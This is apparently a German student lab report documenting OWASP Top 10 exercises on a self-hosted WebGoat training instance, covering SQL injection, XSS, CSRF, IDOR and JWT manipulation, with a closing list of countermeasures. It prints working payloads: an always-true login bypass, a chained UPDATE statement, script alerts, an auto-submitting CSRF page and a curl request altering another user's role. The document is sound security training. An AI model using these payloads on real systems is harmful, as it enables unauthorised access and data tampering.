# KN-Webgoat-01 – OWASP Top 10 mit WebGoat

Dokumentation der durchgeführten Übungen zu SQL Injection, XSS, CSRF, Broken Access Control (IDOR) und Broken Authentication (JWT) auf einer selbst gehosteten WebGoat-Instanz (AWS EC2).

## Setup

- WebGoat lief als Docker-Container auf einer AWS EC2-Instanz, erreichbar über Port `8080`.
- Zugriff über `http://<EC2-IP>:8080/WebGoat`.

![alt text](<Bildschirmfoto 2026-07-07 um 14.07.41.png>)

---

## A3 – Injection: SQL Injection

### Login Bypass
Login-Formular mit dem Payload `' OR '1'='1` umgangen. Die eingegebene TAN verändert die WHERE-Bedingung so, dass sie immer wahr ist, wodurch die Passwortprüfung wirkungslos wird.

![alt text](<Bildschirmfoto 2026-07-03 um 08.49.39.png>)

### Compromising Integrity with Query Chaining
Mit dem Payload
```
3SL99A'; UPDATE employees SET salary=999999 WHERE userid=37648 --
```
im TAN-Feld wurde per Query-Chaining (`;`-Metacharacter) eine zweite SQL-Anweisung angehängt. Ergebnis: Das eigene Gehalt (John Smith) wurde von ursprünglich niedrigerem Wert auf **999'999** geändert – erfolgreich abgeschlossen.

**Erkenntnis:** Da die Nutzereingabe direkt in die SQL-Query eingebaut wird (kein Prepared Statement), können beliebige zusätzliche Anweisungen eingeschleust werden.

![alt text](<Bildschirmfoto 2026-07-03 um 08.52.42.png>)

---

## A3 – Cross-Site Scripting (XSS)

### Reflected XSS
Im Kreditkartenfeld des "Shopping Cart"-Formulars wurde folgender Payload eingegeben:
```html
<script>alert('Reflected XSS')</script>
```
Der Alert wurde ausgelöst ("Reflected XSS") – die Eingabe wurde ungefiltert in die HTTP-Antwort zurückgespiegelt und vom Browser als Skript ausgeführt.

### Stored XSS
Im Kommentarfeld der "Cross Site Scripting (stored)"-Lektion wurde ein Skript-Payload gespeichert. Beim erneuten Laden der Seite löste sich der Alert ("Stored XSS") automatisch aus, ohne dass eine neue Eingabe nötig war – die Payload liegt persistent in der Datenbank und betrifft alle Besucher der Seite.

![alt text](<Bildschirmfoto 2026-07-03 um 09.13.15.png>)
![alt text](<Bildschirmfoto 2026-07-03 um 09.25.21.png>)

---

## Cross-Site Request Forgery (CSRF)

### Basic Get CSRF Exercise
Analyse der Zielanfrage ergab: `GET /WebGoat/csrf/basic-get-flag` (keine Parameter nötig).

Erstellte Angriffsdatei `csrf-attack.html`:
```html
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"></head>
<body>
  <h1>Herzlichen Glückwunsch! Sie haben gewonnen!</h1>
  <form id="csrfForm" action="http://<EC2-IP>:8080/WebGoat/csrf/basic-get-flag" method="POST">
  </form>
  <script>document.getElementById("csrfForm").submit();</script>
</body>
</html>
```
Da der Endpunkt tatsächlich **GET** statt POST erwartete, wurde stattdessen die URL direkt aufgerufen bzw. per `<img>`-Tag angesprochen. Server-Antwort:
```json
{
  "flag": 19341,
  "success": true,
  "message": "Congratulations! Appears you made the request from a separate host."
}
```
Die Flag `19341` wurde erfolgreich im WebGoat-Formular bestätigt.

![alt text](<Bildschirmfoto 2026-07-03 um 10.40.46.png>)
![alt text](<Bildschirmfoto 2026-07-03 um 10.42.38.png>)

**Erkenntnis:** Der Server erkennt anhand von Herkunftsmerkmalen (z.B. Referrer/Origin), dass die Anfrage nicht aus der eigentlichen Anwendung, sondern von einem separaten Host stammt – genau das simuliert einen echten CSRF-Angriff.

---

## A1 – Broken Access Control: Insecure Direct Object References (IDOR)

### Observing Differences & Behaviors
Vergleich des sichtbaren Profils (`name`, `color`, `size`) mit der rohen Server-Antwort ergab zwei zusätzliche, nicht angezeigte Felder: **`role`** und **`userId`**.

### View Your Own Profile Another Way
Eigenes Profil über den direkten REST-Pfad abgerufen:
```
WebGoat/IDOR/profile/2342384
```
Antwort: `{role=3, color=yellow, size=small, name=Tom Cat, userId=2342384}`

![alt text](<Bildschirmfoto 2026-07-03 um 10.51.19.png>) ![alt text](<Bildschirmfoto 2026-07-03 um 11.16.43.png>) ![alt text](<Bildschirmfoto 2026-07-06 um 18.58.52 (2).png>)
![alt text](<Bildschirmfoto 2026-07-06 um 18.59.00.png>)
![alt text](<Bildschirmfoto 2026-07-06 um 19.49.21.png>)

### IDOR View Other Profile
Durch Ausprobieren benachbarter IDs wurde ein fremdes Profil gefunden:
```
GET /WebGoat/IDOR/profile/2342388
```
Antwort:
```json
{
  "lessonCompleted": true,
  "feedback": "Well done, you found someone else's profile",
  "output": "{role=3, color=brown, size=large, name=Buffalo Bill, userId=2342388}",
  "assignment": "IDORViewOtherProfile"
}
```
![alt text](<Bildschirmfoto 2026-07-07 um 12.44.55.png>)
![alt text](<Bildschirmfoto 2026-07-07 um 13.21.28.png>)

### IDOR Edit Other Profile
Mit `curl` wurde das fremde Profil (Buffalo Bill) direkt über die API verändert:
```bash
curl -X PUT "http://localhost:8080/WebGoat/IDOR/profile/2342388" \
  -H "Cookie: JSESSIONID=<session-id>" \
  -H "Content-Type: application/json" \
  -d '{"userId":"2342388","role":1,"name":"Buffalo Bill","color":"red","size":"large"}'
```
Nach Anpassung der `role` auf einen niedrigeren Wert (`1`) war die Bearbeitung erfolgreich:
```json
{
  "lessonCompleted": true,
  "feedback": "Well done, you have modified someone else's profile (as displayed below)",
  "output": "{role=1, color=red, size=large, name=Buffalo Bill, userId=2342388}",
  "assignment": "IDOREditOtherProfile"
}
```

**Erkenntnis:** Der Server prüfte bei keiner der Anfragen, ob die angefragte/veränderte `userId` tatsächlich zum eingeloggten Benutzer gehört – reine Autorisierungslücke (horizontale und durch die Rollenänderung zusätzlich vertikale Privilegienerweiterung).

---

## A7 – Identification and Authentication Failures: JWT

![alt text](<Bildschirmfoto 2026-07-07 um 13.31.05 (2).png>) ![alt text](<Bildschirmfoto 2026-07-07 um 13.31.05.png>) ![alt text](<Bildschirmfoto 2026-07-07 um 13.37.09.png>) ![alt text](<Bildschirmfoto 2026-07-07 um 13.59.01.png>)

### Decoding a JWT Token
Der bereitgestellte Token wurde auf jwt.io dekodiert:
- **Header:** `{"alg":"HS256"}`
- **Payload:** enthielt u.a. `"user_name": "user"`, `authorities`, `client_id`, `exp`, `jti`, `scope`

Der Benutzername `user` wurde korrekt aus dem Payload ausgelesen und im entsprechenden Feld bestätigt.

### JWT Signing – Admin werden
Ziel: den eigenen Token so verändern, dass die Anwendung den Benutzer als Admin akzeptiert, und danach die Abstimmung ("Admin lost password"-Challenge) zurücksetzen.

Beobachtungen aus den Cookies (Application-Tab):
- `JSESSIONID`: Session-Cookie
- `access_token`: enthält den JWT (`eyJhbGciOiJIUzUxMiJ9...`)

Nach Manipulation des Tokens (Rolle/Benutzer angepasst) und erneutem Setzen des Cookies wurde die Aufgabe erfolgreich abgeschlossen – begrüsst als **"Welcome back, Tom"** mit Admin-Sicht auf die Abstimmung, Bestätigungsmeldung: *"Herzlichen Glückwunsch! Sie haben diesen Auftrag erfolgreich abgeschlossen."*

**Erkenntnis:** Da der Client den Token selbst lesen/verändern kann und die serverseitige Prüfung an dieser Stelle umgangen werden konnte, zeigt sich die Gefahr unzureichend abgesicherter JWT-Verifikation (z.B. fehlende strikte Algorithmus-/Signaturprüfung).

---

## Zusammenfassung: OWASP-Bezug

| Übung | OWASP Top 10 Kategorie |
|---|---|
| SQL Injection | A03 – Injection |
| Cross-Site Scripting | A03 – Injection |
| CSRF | A01 – Broken Access Control |
| IDOR | A01 – Broken Access Control |
| JWT / Broken Auth | A07 – Identification and Authentication Failures |

## Gegenmassnahmen (Kurzüberblick)

- **SQL Injection:** Prepared Statements / parametrisierte Queries
- **XSS:** konsequentes Output-Encoding, Content-Security-Policy
- **CSRF:** CSRF-Tokens, `SameSite=Strict`-Cookies
- **IDOR:** serverseitige Autorisierungsprüfung pro Objekt/Benutzer
- **JWT:** feste Algorithmus-Whitelist, kurze Ablaufzeiten, serverseitige Signaturprüfung
